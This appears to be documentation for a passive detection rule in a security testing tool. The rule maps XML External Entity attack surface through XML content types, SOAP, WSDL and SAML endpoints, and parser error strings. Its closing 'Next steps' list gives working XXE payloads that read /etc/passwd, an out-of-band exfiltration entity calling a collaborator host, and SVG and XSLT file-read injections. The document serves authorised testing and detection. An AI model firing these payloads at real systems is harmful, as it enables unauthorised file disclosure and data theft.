# XXE / XML Processing Surface

**ID:** `hunt-xxe-xml-processing-surface`
**Category:** Injection
**Kind:** Passive
**Colour:** `#f59e0b`

## What it detects

Maps the XML External Entity (XXE) attack surface by identifying XML content in requests, SOAP/WSDL/XMLRPC endpoints, SAML authentication flows, and XML parser error messages in responses. Creates separate findings for each distinct signal type so analysts can prioritise — confirmed SOAP responses and parser errors rank highest, while XML content-type detection provides surface mapping. References `skills/xxe-injection/`.

## Detection criteria

- **XML input surface (request-side):** `Content-Type` containing `application/xml`, `text/xml`, `application/soap+xml`, `application/xhtml+xml`, or `image/svg+xml`; request body starting with `<?xml`, containing `<!DOCTYPE`, `<!ENTITY`, `<soap:`, or `<soapenv:`; multipart uploads with `.xml`, `.svg`, `.xsl`, `.xslt`, `.dtd`, or `.wsdl` filenames
- **SOAP / WSDL endpoint surface:** Paths or query strings matching `?wsdl`, `/wsdl`, `/soap`, `/ws/`, `/services/`, `/xmlrpc`, `/xmlrpc.php`
- **SOAP / XMLRPC response confirmed:** Response body contains `<methodResponse>`, `<fault>`, `<soap:Fault>`, or `<faultstring>`
- **SAML surface:** Paths matching `/saml` or `/sso`; request or response body containing `SAMLResponse`, `SAMLRequest`, `<samlp:`, or `<saml:`
- **XML parser errors in response:** `SAXParseException`, `XMLReader`, `XMLParser`, `DOMParser`, `SimpleXML`, `DOCTYPE is disallowed when the feature`, `FEATURE_SECURE_PROCESSING`, `entity not allowed`, `XML parser error`, `Failed to parse XML`, `com.sun.xml.`, `org.xml.sax.`, `javax.xml.`, `Premature end of file`, `Content is not allowed in prolog`

## Signal output

- **Title:** `DETECT: XML Input Surface (XXE Candidate)`, `DETECT: SOAP / WSDL Endpoint Surface`, `DETECT: SOAP / XMLRPC Response Confirmed`, `DETECT: SAML XML Processing Surface`, `DETECT: XML Parser Error in Response (<parser name>)`
- **Reporter:** `openhunt-detect`
- **Dedup:** `detect:hunt-xxe-xml-surface:<host>:<path>:<slug>`

## False positive rate

**Low for High confidence signals** — XML parser error patterns (`SAXParseException`, Java XML package names, `DOCTYPE is disallowed`) are highly distinctive. SOAP response element names (`<soap:Fault>`, `<methodResponse>`) rarely appear outside actual SOAP implementations. **Medium for surface-mapping signals** — XML `Content-Type` headers and WSDL path patterns are accurate at identifying XML processing but do not confirm exploitability.

## Next steps

- For XML input surface: inject XXE entity — `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` before root element; use blind/OOB variant if no error output
- For SOAP/WSDL: fetch the WSDL at `?wsdl` to enumerate all operations; inject XXE into each SOAP body parameter
- For SAML: base64-decode the SAMLResponse/SAMLRequest, inject XXE entity before root element, re-encode and submit
- For parser errors: server is parsing XML and leaking internals — try OOB exfiltration: `<!ENTITY xxe SYSTEM "http://collaborator.net/">`
- For SVG uploads: embed `<image xlink:href="file:///etc/passwd"/>` or external entity
- For XSLT/XSL: test for XSLT injection (`<xsl:value-of select="document('file:///etc/passwd')"/>`)

## Community workflow overlap

The community `detect-viewstate` workflow detects `__VIEWSTATE` ASP.NET parameters (a form of XML serialization) but does not cover general XML content types, SOAP/WSDL endpoints, SAML flows, or XML parser error patterns. This workflow is complementary and non-overlapping.
